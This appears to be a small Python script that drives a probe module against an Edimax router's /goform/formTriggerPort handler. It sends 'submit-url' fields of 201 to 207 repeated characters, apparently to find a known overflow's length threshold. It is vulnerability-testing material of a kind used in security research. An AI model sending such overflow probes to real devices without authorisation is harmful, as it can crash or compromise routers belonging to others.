import sys
sys.path.insert(0, '/tmp')
import edimax_known_cve_probe2 as p
p.OUT = '/tmp/edimax-redirect-threshold2.json'
cases = []
for n in (201, 202, 203, 204, 205, 206, 207):
    cases.append({'name':f'formTriggerPort_submiturl_{n}','path':'/goform/formTriggerPort','body':f'submit-url={"A"*n}','markers':[]})
p.CASES = cases
p.main()
